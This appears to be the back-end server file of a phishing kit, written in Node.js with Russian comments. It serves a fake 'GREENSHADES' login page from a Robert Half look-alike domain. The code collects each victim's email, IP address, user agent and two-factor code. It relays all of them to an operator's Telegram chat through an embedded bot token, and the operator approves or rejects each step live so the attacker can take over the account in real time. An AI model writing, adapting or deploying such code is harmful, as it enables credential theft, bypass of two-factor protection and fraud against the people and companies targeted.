// server.js
import express from 'express';
import bodyParser from 'body-parser';
import TelegramBot from 'node-telegram-bot-api';
import cors from 'cors';

// === НАСТРОЙКИ ===
// ⚠️ На реальном проекте лучше регенерни токен у BotFather
const TELEGRAM_BOT_TOKEN = '8213574008:AAEhV1DtPQXScqu8it5W2W8CfPsMGmyLYU8';
const TELEGRAM_CHAT_ID = -1003418667931; // номер, без кавычек

// Инициализируем бота
const bot = new TelegramBot(TELEGRAM_BOT_TOKEN, { polling: true });

// Простое хранилище сессий в памяти
const sessions = {};
// sessions[sessionId] = { email, ip, userAgent, code, status }

const app = express();

// Разрешаем запросы с твоего сайта
app.use(cors({
  origin: 'https://online-roberthalf.com', // твой домен на ISP
}));

// Парсим JSON-тело запросов
app.use(bodyParser.json());

// Отдаём статику из текущей папки (где лежат index.html, verification.html, css/)
app.use(express.static('.'));

// === 1. Старт логина ===
app.post('/api/start-login', (req, res) => {
  const { email } = req.body;
  if (!email) return res.status(400).json({ error: 'Email is required' });

  // ----- IP + User-Agent -----
  let ip = req.headers['x-forwarded-for'] || req.connection.remoteAddress || '';

  // если список IP через запятую — берём первый
  ip = String(ip).split(',')[0].trim();

  // убираем IPv6-мусор вида "::ffff:192.168.0.1"
  if (ip.startsWith('::ffff:')) {
    ip = ip.replace('::ffff:', '');
  }

  if (!ip) ip = 'Unknown IP';

  const userAgent = req.headers['user-agent'] || 'Unknown User Agent';

  // красивый sessionId
  const sessionId = `session_${Date.now()}`;

  sessions[sessionId] = {
    email,
    ip,
    userAgent,
    status: 'waiting',
  };

  const message = `
<b>🔐 NEW LOGIN ATTEMPT - GREENSHADES</b>

📧 <b>Email:</b> ${email}

🌐 <b>IP:</b> ${ip}

🖥️ <b>User Agent:</b> <i>${userAgent}</i>

🆔 <b>Session:</b> ${sessionId}

⏳ <i>Waiting for approval...</i>
`;

  bot.sendMessage(TELEGRAM_CHAT_ID, message, {
    parse_mode: 'HTML',
    reply_markup: {
      inline_keyboard: [
        [
          {
            text: '✅ Approve & Request 2FA',
            callback_data: `request2fa:${sessionId}`,
          },
          {
            text: '❌ Deny',
            callback_data: `deny_login:${sessionId}`,
          },
        ],
      ],
    },
  });

  res.json({ sessionId });
});

// === 2. Клиент спрашивает статус своей сессии ===
app.get('/api/login-status/:sessionId', (req, res) => {
  const { sessionId } = req.params;
  const session = sessions[sessionId];
  if (!session) return res.json({ status: 'not_found' });
  res.json({ status: session.status || 'waiting' });
});

// === 3. Приходит 2FA-код ===
app.post('/api/submit-2fa', (req, res) => {
  const { sessionId, code } = req.body;
  const session = sessions[sessionId];

  if (!session) return res.status(400).json({ error: 'Session not found' });
  if (!code) return res.status(400).json({ error: 'Code is required' });

  session.code = code;
  session.status = 'code_sent';

  // форматируем время как 06.12.2025, 16:14:45
  const now = new Date();
  const formattedTime = now.toLocaleString('ru-RU', {
    day: '2-digit',
    month: '2-digit',
    year: 'numeric',
    hour: '2-digit',
    minute: '2-digit',
    second: '2-digit',
  });

  const msg = `
<b>✅ VERIFICATION CODE ENTERED - GREENSHADES</b>

📧 <b>Email:</b> ${session.email}

🔐 <b>Verification Code:</b> <code>${code}</code>

📅 <b>Time:</b> ${formattedTime}
`;

  bot.sendMessage(TELEGRAM_CHAT_ID, msg, {
    parse_mode: 'HTML',
    reply_markup: {
      inline_keyboard: [
        [
          {
            text: '✅ Approve 2FA',
            callback_data: `approve2fa:${sessionId}`,
          },
          {
            text: '❌ Request again',
            callback_data: `request_again:${sessionId}`,
          },
        ],
      ],
    },
  });

  res.json({ ok: true });
});

// === 4. Обработка кнопок в боте ===
bot.on('callback_query', (query) => {
  const data = query.data || '';
  const [action, sessionId] = data.split(':');
  const session = sessions[sessionId];

  if (!session) {
    bot.answerCallbackQuery(query.id, {
      text: 'Сессия не найдена',
      show_alert: true,
    });
    return;
  }

  if (action === 'request2fa') {
    // Первая кнопка: "✅ Approve & Request 2FA"
    session.status = '2fa_requested';
    bot.answerCallbackQuery(query.id, { text: '2FA requested' });

  } else if (action === 'deny_login') {
    // Вторая кнопка на первом шаге: "❌ Deny"
    session.status = 'ignored';
    bot.answerCallbackQuery(query.id, { text: 'Login denied' });

  } else if (action === 'approve2fa') {
    // Первая кнопка на втором шаге: "✅ Approve 2FA"
    session.status = 'approved';
    bot.answerCallbackQuery(query.id, { text: '2FA approved' });

  } else if (action === 'request_again') {
    // Вторая кнопка на втором шаге: "❌ Request again"
    session.status = 'denied';
    bot.answerCallbackQuery(query.id, { text: 'Enter code again' });
  }
});

// === 5. Старт сервера ===
const PORT = 3000;
app.listen(PORT, () => {
  console.log(`Server started on http://localhost:${PORT}`);
});
